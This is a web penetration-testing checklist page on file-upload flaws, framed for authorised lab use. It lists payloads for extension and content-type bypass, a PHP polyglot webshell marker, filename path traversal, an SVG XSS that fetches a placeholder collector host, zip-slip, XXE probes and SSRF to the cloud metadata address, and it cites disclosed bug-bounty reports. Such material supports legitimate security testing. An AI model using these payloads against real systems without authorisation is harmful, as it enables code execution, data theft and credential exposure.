<!-- status: done -->
## WEB-FXN-16 · File-upload feature {#web-fxn-16}

> <span class="tag">`[AdvWebPentestChecklist]`</span> · **Teaches back to** [WEB-SRV-03](#web-srv-03) · **🔧 Payload bank** [→34](#web-hunt-34) · **Checks** 11 (6×P1, 3×P2)

> ⚠ **Lab / authorised use only — can modify data, run code, bypass auth, or disrupt service.** Benign proof only; never run in production.

**Feature focus.** Feature · any upload (avatar, attachment, import, doc) — comprehensive, step-by-step. Benign proof only (a harmless marker, an OOB ping). Tooling: Burp (Proxy/Repeater), your collector.

### Checks (priority order)

#### 🔴 **P1** Executable upload / extension & type bypass
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** the app accepts uploads and may store them in a web-reachable, executable path.

1. Upload a benign marker script (prints a fixed string) with a bypassed extension/content-type, one trick at a time.
2. Find exactly where the file is served (copy the returned URL); request it directly.
3. Check whether it executes (returns your marker) vs is served as text/download.

~~~~text
PAYLOAD: shell.php%00.jpg · shell.pHp · shell.php. · Content-Type: image/png on a .php body · shell.php;.jpg
~~~~

**Confirm:** the uploaded file is served and executes your marker.  
**Escalate:** upload→RCE. Confirm with the marker and STOP — no OS commands.

#### 🔴 **P1** Path traversal in filename
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** the client filename is used to build the stored path.

1. Set the filename to a ../ traversal targeting a benign writable location.
2. Check whether the file lands outside the upload dir (your own test path).

~~~~text
PAYLOAD: filename=../../tmp/poc.txt · filename=../../../benign
~~~~

**Confirm:** the file lands outside the intended directory.  
**Escalate:** overwrite a config/script → RCE/defacement.

#### 🔴 **P1** EXIF / metadata & SVG XSS retained
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** uploaded images are served back to users.

1. Upload a JPEG with GPS EXIF; fetch the served file unauthenticated and check the metadata survived.
2. Upload an SVG with inline script; open it in a browser context.

~~~~text
PAYLOAD: image with GPS EXIF · SVG <svg onload=fetch('//YOUR-COLLECTOR')>
~~~~

**Confirm:** the served file keeps GPS, or the SVG executes.  
**Escalate:** location leak / stored XSS.

#### 🔴 **P1** Cross-user file access (IDOR) / unauth URL
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** uploaded files get a URL.

1. Upload as account B; fetch its URL with no cookies and as account A.
2. Enumerate adjacent/incrementing ids for other users' files.

~~~~text
PAYLOAD: GET /uploads/1042.jpg (no auth) · /uploads/{B-id}
~~~~

**Confirm:** another user's file is retrievable.  
**Escalate:** data leak at scale.

#### 🟠 **P2** XXE / formula / zip-slip via parsed files
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** uploads are parsed server-side (DOCX/XLSX/SVG/CSV/ZIP).

1. Upload an OOXML/SVG carrying a benign OOB XXE entity; watch your collector.
2. Upload a CSV with a formula cell; upload a ZIP with ../ entries (zip-slip) to a benign path.

~~~~text
PAYLOAD: CSV =1+1 then =HYPERLINK marker · ZIP entry ../poc.txt · SVG/OOXML external-entity probe
~~~~

**Confirm:** the parser triggers XXE (OOB) / formula eval / zip-slip write.  
**Escalate:** file read / RCE / overwrite. Benign markers only.

#### 🟠 **P2** Content-type / magic-byte confusion & polyglot
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** validation checks file type by magic bytes or content-type.

1. Prepend valid magic bytes to a script (e.g. GIF89a; then the script body).
2. Mismatch content-type vs extension and upload; confirm it's accepted and served executable.

~~~~text
PAYLOAD: GIF89a;<?php echo 'MARKER';?> saved as shell.php
~~~~

**Confirm:** the polyglot bypasses the type check and executes.  
**Escalate:** stored RCE/XSS.

#### 🟡 **P3** Size / count / DoS limits
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** upload limits exist (or don't).

1. Test a missing size cap with a large sparse file; a small decompression bomb; many files at once.
2. Measure resource use gently and stop at a clear signal.

~~~~text
PAYLOAD: large sparse file · small zip bomb (controlled) · many small files
~~~~

**Confirm:** no effective size/count/resource limit.  
**Escalate:** DoS — keep it gentle and authorized.

#### 🟠 **P2** SSRF via import-by-URL / remote fetch
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** the upload accepts a URL instead of a file.

1. Point the import URL at your collector and confirm the server fetches it (OOB).
2. Then point it at cloud metadata / an internal host and observe response/timing.

~~~~text
PAYLOAD: import_url=http://YOUR-COLLECTOR · http://169.254.169.254/latest/meta-data/
~~~~

**Confirm:** the server fetches your URL / an internal resource.  
**Escalate:** SSRF (see the SSRF bug-library page).

#### Named exploit chains (disclosed reports)
<span class="tag">`[AdvWebPentestChecklist]`</span>

1. Real chains from disclosed HackerOne reports. Observe/recon freely; green-light before any state-changing exploit step, prove benignly (a harmless marker, an OOB ping), then stop.

#### 🔴 **P1** Webshell via extension / content-type bypass → RCE · H1 #506646 (Starbucks, 688 votes) · #900179 (DoD)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** the upload filter can be tricked into storing an executable server-side script in a web-reachable path.

1. Upload shell.asp/.aspx/.php with a trailing space or double extension / fake content-type to pass the check.
2. Request the stored file; have it echo a unique benign marker only.

~~~~text
PAYLOAD: shell.asp%20 · shell.php.jpg · Content-Type: image/jpeg on a script body
~~~~

**Confirm:** the file executes and returns your marker. Stop — no OS commands, no further access.  
**Impact:** unrestricted upload → RCE.

#### 🔴 **P1** XXE via image XMP metadata / SVG upload · H1 #836877 (Informatica, 138 votes) · #845832 (Lab45)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** the server parses uploaded image XML (JPEG XMP, SVG) with external entities on.

1. Embed a benign external-entity probe (OOB to your collector) in the XMP block or SVG.
2. Upload as avatar/attachment.

**Confirm:** your collector receives the OOB callback.  
**Impact:** XXE → file read / SSRF. OOB only.
